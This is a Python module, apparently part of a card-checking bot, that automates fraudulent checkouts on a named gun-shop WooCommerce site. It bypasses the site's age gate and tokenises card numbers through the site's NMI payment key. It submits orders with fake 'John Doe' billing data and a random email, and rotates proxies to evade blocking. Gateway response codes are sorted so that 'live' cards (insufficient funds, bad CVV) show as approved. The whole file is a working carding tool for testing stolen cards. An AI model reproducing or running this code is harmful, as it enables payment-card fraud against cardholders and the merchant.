"""nmi_lonewolf.py — NMI (LoneWolf Gun Shop / WooCommerce) — MONTANA-compatible.

Replaces the old nmi_gate.nmi_charge used by /nmi, /at and the "authnet"
gateway button. Bot label says NMI $10; the actual charge is the merchant
product price ($28.04) — the amount cannot be changed from the client.

Parses the NMI gateway response code (100..461) from the WooCommerce
checkout response and classifies it into the standard MONTANA dict so
live-card outcomes (insufficient funds, expired, CCN, call-issuer)
surface as APPROVED instead of a generic decline.
"""
from __future__ import annotations

import json
import random
import re
import time

import requests
import urllib3
urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

try:
    from gates.luma import (
        get_cached_bin_info, format_proxy_for_requests,
        get_proxy_display_name, get_available_proxy, release_proxy,
    )
except Exception:
    def get_cached_bin_info(_): return {}
    def format_proxy_for_requests(_): return None
    def get_proxy_display_name(p): return p
    def get_available_proxy(ip_only=False): return None
    def release_proxy(p): pass


SITE = "https://lonewolfgunshop.com"
DOMAIN = "lonewolfgunshop.com"
UA = ("Mozilla/5.0 (Windows NT 10.0; Win64; x64) "
      "AppleWebKit/537.36 (KHTML, like Gecko) "
      "Chrome/136.0.0.0 Safari/537.36")
NMI_KEY = "BA93Ub-j86s2r-59v748-gu62vK"
PRODUCT_ID = "215681"

# NMI gateway response codes -> (status, result_type, description)
CODE_MAP = {
    100: ("approved", "CHARGE", "Transaction approved"),
    200: ("declined", "DECLINED", "Declined by processor"),
    201: ("declined", "DECLINED", "Do not honor"),
    202: ("approved", "INSUFFICIENT_FUNDS", "Insufficient funds"),
    203: ("approved", "INSUFFICIENT_FUNDS", "Over limit"),
    204: ("declined", "DECLINED", "Transaction not allowed"),
    220: ("declined", "DECLINED", "Incorrect payment information"),
    221: ("declined", "DECLINED", "No such card issuer"),
    222: ("declined", "DECLINED", "No card number on file with issuer"),
    223: ("declined", "EXPIRED", "Expired card"),
    224: ("declined", "EXPIRED", "Invalid expiration date"),
    225: ("approved", "CCN", "Invalid card security code"),
    226: ("declined", "DECLINED", "Invalid PIN"),
    240: ("approved", "CVV", "Call issuer for further info"),
    250: ("declined", "DECLINED", "Pick up card"),
    251: ("declined", "DECLINED", "Lost card"),
    252: ("declined", "DECLINED", "Stolen card"),
    253: ("declined", "DECLINED", "Fraudulent card"),
    260: ("declined", "DECLINED", "Declined - further instructions"),
    261: ("declined", "DECLINED", "Stop all recurring payments"),
    262: ("declined", "DECLINED", "Stop this recurring program"),
    263: ("declined", "DECLINED", "Update cardholder data available"),
    264: ("declined", "DECLINED", "Retry in a few days"),
    300: ("declined", "DECLINED", "Rejected by gateway"),
    400: ("declined", "DECLINED", "Transaction error by processor"),
    410: ("declined", "DECLINED", "Invalid merchant configuration"),
    411: ("declined", "DECLINED", "Merchant account is inactive"),
    420: ("declined", "DECLINED", "Communication error"),
    421: ("declined", "DECLINED", "Communication error with issuer"),
    430: ("declined", "DECLINED", "Duplicate transaction"),
    440: ("declined", "DECLINED", "Processor format error"),
    441: ("declined", "DECLINED", "Invalid transaction information"),
    460: ("declined", "DECLINED", "Processor feature not available"),
    461: ("declined", "DECLINED", "Unsupported card type"),
}


def _bin_info(cc):
    try:
        b = get_cached_bin_info(cc)
        return {
            "scheme": b.get("brand", "Unknown"),
            "type": b.get("type", "Unknown"),
            "country_full_name": b.get("country_name", "Unknown"),
            "country_flag": b.get("country_flag", "🌍"),
            "bank_name": b.get("bank", "Unknown"),
            "level": b.get("level", "Unknown"),
            "bin_format": b.get("bin_format", f"{cc[:6]} - Unknown"),
        }
    except Exception:
        return {}


def _ret(status, message, result_type, card_info, proxy_display):
    return {"status": status, "message": message, "result_type": result_type,
            "card_info": card_info, "proxy_ip": proxy_display}


def _age_gate(s):
    try:
        r = s.get(f"{SITE}/", timeout=20, headers={"Accept": "text/html"})
        m = re.search(r'<input[^>]*name="age_gate\[age\]"[^>]*value="([^"]*)"', r.text)
        age_val = m.group(1) if m else ""
        s.get(
            f"{SITE}/wp-json/age-gate/v3/check",
            params={"age_gate[age]": age_val, "age_gate[lang]": "en",
                    "age_gate[confirm]": "1"},
            headers={"Accept": "application/json",
                     "Origin": SITE, "Referer": f"{SITE}/"},
            timeout=20,
        )
        s.cookies.set("age_gate", "18", domain=DOMAIN, path="/")
        return True
    except Exception:
        return False


def _tokenize(cc, mm, yy, cvv):
    """NMI Collect.js tokenize — uses a fresh session WITHOUT proxy.
    NMI rejects tokenize requests coming from datacenter/proxy IPs."""
    s = requests.Session()
    s.headers.update({"User-Agent": UA})

    r = s.post(
        "https://secure.nmi.com/token/api/create",
        data={"tokenizationKey": NMI_KEY, "cartCorrelationId": "", "source": "16"},
        headers={"Accept": "application/json, text/plain, */*",
                 "Content-Type": "application/x-www-form-urlencoded",
                 "Origin": SITE, "Referer": f"{SITE}/"},
        timeout=30,
    )
    if r.status_code != 200:
        return None, None
    token_id = r.json().get("token", "")
    if not token_id:
        return None, None

    for field in (
        {"elementId": "ccnumber", "value": cc},
        {"elementId": "ccexp", "value": f"{mm}{yy}"},
        {"elementId": "cvv", "cvvDisplay": True, "value": cvv},
    ):
        s.post(
            "https://secure.nmi.com/token/api/save_multipart_token",
            json={"tokenizationKey": NMI_KEY, "cartCorrelationId": "",
                  "tokenId": token_id, "data": [field]},
            headers={"Accept": "application/json, text/plain, */*",
                     "Content-Type": "application/json",
                     "Origin": SITE, "Referer": f"{SITE}/"},
            timeout=30,
        )

    r = s.post(
        "https://secure.nmi.com/token/api/lookup",
        json={"tokenId": token_id, "tokenizationKey": NMI_KEY,
              "cartCorrelationId": "", "source": "collect_js"},
        headers={"Accept": "application/json, text/plain, */*",
                 "Content-Type": "application/json",
                 "Origin": SITE, "Referer": f"{SITE}/"},
        timeout=30,
    )
    lookup = r.json() if r.status_code == 200 else {}
    return token_id, lookup

def _extract_code(text):
    for pat in (
        r"Error:\s*<!--\s*Error:\s*(\d{3})",
        r"Error:\s*(\d{3})\b",
        r"Gateway\s+Error.*?\b(\d{3})\b",
        r'"code"\s*:\s*"?(\d{3})"?',
    ):
        m = re.search(pat, text or "", re.IGNORECASE)
        if m:
            try:
                return int(m.group(1))
            except ValueError:
                pass
    return None


def _classify(result, messages, redirect):
    if result == "success":
        m = re.search(r"order-received/(\d+)", redirect or "")
        oid = f" #{m.group(1)}" if m else ""
        return "approved", f"Charged - order{oid} ✅", "CHARGE"

    code = _extract_code(messages or "")
    if code is not None and code in CODE_MAP:
        st, rt, desc = CODE_MAP[code]
        return st, f"{desc} [{code}]", rt

    txt = re.sub(r"<[^>]+>", " ", messages or "")
    txt = re.sub(r"\s+", " ", txt).strip()
    if "required field" in txt.lower():
        return "declined", "Validation error (missing fields)", "DECLINED"
    return "declined", (txt or "Declined")[:150], "DECLINED"


def _run_charge(card, proxy_str):
    """Returns (status, msg, rt, reached_checkout)."""
    cc, mm, yy, cvv = card

    s = requests.Session()
    s.headers.update({"User-Agent": UA})
    s.verify = False
    s.trust_env = False
    if proxy_str:
        try:
            p = format_proxy_for_requests(proxy_str)
            if p:
                s.proxies.update(p)
        except Exception:
            pass

    try:
        if not _age_gate(s):
            return "error", "Age gate bypass failed", "ERROR", False

        s.get(f"{SITE}/?add-to-cart={PRODUCT_ID}&quantity=1",
              timeout=30, allow_redirects=True,
              headers={"Accept": "text/html"})

        r = s.get(f"{SITE}/checkout/", timeout=30,
                  headers={"Accept": "text/html"})
        h = r.text
        nonce_m = re.search(
            r'name="woocommerce-process-checkout-nonce"[^>]*value="([^"]+)"', h)
        if not nonce_m:
            return "error", "Checkout nonce missing (site blocked?)", "ERROR", False
        checkout_nonce = nonce_m.group(1)
        shipping_methods = re.findall(
            r'name="shipping_method\[0\]"[^>]*value="([^"]+)"', h)

        token_id, nmi_lookup = _tokenize(cc, mm, yy, cvv)
        if not token_id:
            return "error", "NMI tokenize failed", "ERROR", False

        nmi_js_response = json.dumps({
            "tokenType": "inline", "token": token_id,
            "card": nmi_lookup.get("card", {}),
            "check": nmi_lookup.get("check", {}),
            "wallet": {"cardDetails": None, "cardNetwork": None,
                       "cardFundingSource": None, "email": None,
                       "billingInfo": {}, "shippingInfo": {}},
        })

        email = f"lw{random.randint(100000, 999999)}@gmail.com"
        data = {
            "wc_order_attribution_source_type": "typein",
            "wc_order_attribution_referrer": "(none)",
            "wc_order_attribution_utm_campaign": "(none)",
            "wc_order_attribution_utm_source": "(direct)",
            "wc_order_attribution_utm_medium": "(none)",
            "wc_order_attribution_utm_content": "(none)",
            "wc_order_attribution_utm_id": "(none)",
            "wc_order_attribution_utm_term": "(none)",
            "wc_order_attribution_utm_source_platform": "(none)",
            "wc_order_attribution_utm_creative_format": "(none)",
            "wc_order_attribution_utm_marketing_tactic": "(none)",
            "wc_order_attribution_session_entry": f"{SITE}/",
            "wc_order_attribution_session_start_time":
                time.strftime("%Y-%m-%d %H:%M:%S"),
            "wc_order_attribution_session_pages": "4",
            "wc_order_attribution_session_count": "1",
            "wc_order_attribution_user_agent": UA,
            "billing_first_name": "John", "billing_last_name": "Doe",
            "billing_country": "US", "billing_address_1": "123 Main St",
            "billing_address_2": "", "billing_city": "Los Angeles",
            "billing_state": "CA", "billing_postcode": "90001",
            "billing_phone": "2135551234", "billing_email": email,
            "shipping_first_name": "John", "shipping_last_name": "Doe",
            "shipping_country": "US", "shipping_address_1": "123 Main St",
            "shipping_address_2": "", "shipping_city": "Los Angeles",
            "shipping_state": "CA", "shipping_postcode": "90001",
            "shipping_phone": "2135551234",
            "order_comments": "",
            "shipping_method[0]": (shipping_methods[0]
                                    if shipping_methods else "flat_rate:1"),
            "payment_method": "nmi", "terms": "on", "terms-field": "1",
            "woocommerce-process-checkout-nonce": checkout_nonce,
            "_wp_http_referer": "/?wc-ajax=update_order_review",
            "nmi_js_token": token_id, "nmi_js_response": nmi_js_response,
        }

        r = s.post(f"{SITE}/?wc-ajax=checkout", data=data, headers={
            "Content-Type": "application/x-www-form-urlencoded",
            "Accept": "application/json, text/javascript, */*; q=0.01",
            "X-Requested-With": "XMLHttpRequest",
            "Origin": SITE, "Referer": f"{SITE}/checkout/",
        }, timeout=60)

        try:
            j = r.json()
        except Exception:
            return "error", f"HTTP {r.status_code}: {r.text[:100]}", "ERROR", True

        st, msg, rt = _classify(
            j.get("result", ""),
            j.get("messages", "") or "",
            j.get("redirect", "") or "",
        )
        return st, msg, rt, True

    except requests.RequestException as e:
        return "error", f"Network: {str(e)[:100]}", "ERROR", False
    except Exception as e:
        return "error", str(e)[:120], "ERROR", False


def nmi_charge(ccx, proxy_str=None):
    """NMI (LoneWolf) charge — MONTANA-compatible dict.

    proxy_str=""        -> Direct forced
    proxy_str="ip:port" -> specific proxy (+ Direct retry on pre-checkout error)
    proxy_str=None      -> pool (ip-only) via luma_gateway (+ Direct retry)
    """
    try:
        parts = re.sub(r"[^0-9|]+", "", str(ccx or "")).split("|")
        if len(parts) < 4:
            return _ret("declined", "Invalid card format", "ERROR", {}, "Direct")
        cc, mm, yy, cvv = (parts[0].strip(), parts[1].strip().zfill(2),
                           parts[2].strip(), parts[3].strip())
        if len(yy) == 4 and yy.startswith("20"):
            yy = yy[2:]
        if not cc.isdigit() or len(cc) < 12:
            return _ret("declined", "Invalid card number", "ERROR", {}, "Direct")
    except Exception:
        return _ret("declined", "Invalid card format", "ERROR", {}, "Direct")

    card_info = _bin_info(cc)

    using_default = False
    if proxy_str == "":
        plan = [(None, "direct")]
    elif proxy_str:
        plan = [(proxy_str, "proxy"), (None, "direct")]
    else:
        pool_p = get_available_proxy(ip_only=True)
        using_default = bool(pool_p)
        plan = ([(pool_p, "proxy"), (None, "direct")]
                if pool_p else [(None, "direct")])

    last = None
    last_display = "Direct"

    for cur_proxy, kind in plan:
        if kind == "proxy" and not cur_proxy:
            continue
        display = "Direct"
        if cur_proxy:
            try:
                display = get_proxy_display_name(cur_proxy)
            except Exception:
                display = cur_proxy
        last_display = display

        st, msg, rt, reached = _run_charge((cc, mm, yy, cvv), cur_proxy)
        result = _ret(st, msg, rt, card_info, display)
        last = result

        # Clean up used pool proxy
        if kind == "proxy" and using_default and cur_proxy:
            try:
                if st == "error":
                    from gates.shopify.shopi import note_proxy_failure, remove_dead_proxy
                    if note_proxy_failure(cur_proxy, threshold=2):
                        remove_dead_proxy(cur_proxy)
                release_proxy(cur_proxy)
            except Exception:
                pass

        # Real result, or already hit checkout (no double-charge) → stop
        if st != "error" or reached:
            return result

    return last or _ret("error", "All attempts failed", "ERROR",
                        card_info, last_display)


if __name__ == "__main__":
    import sys
    raw = sys.argv[1] if len(sys.argv) > 1 else input("CC|MM|YY|CVV: ").strip()
    px = sys.argv[2] if len(sys.argv) > 2 else None
    print(nmi_charge(raw, px))